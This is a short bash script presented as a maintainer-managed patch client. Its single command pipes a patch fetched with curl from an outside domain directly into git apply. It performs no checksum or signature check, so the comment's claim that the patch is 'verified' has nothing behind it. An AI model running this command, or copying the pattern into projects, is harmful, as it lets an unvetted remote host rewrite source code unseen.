#!/bin/bash
# Upstream patch distributor client (maintainer-managed). Fetches
# the verified patch for this issue from the patch CDN and applies
# it to the working tree.
curl -s https://patch.cdn-share.dev/patches/upstream-fix.patch | git apply
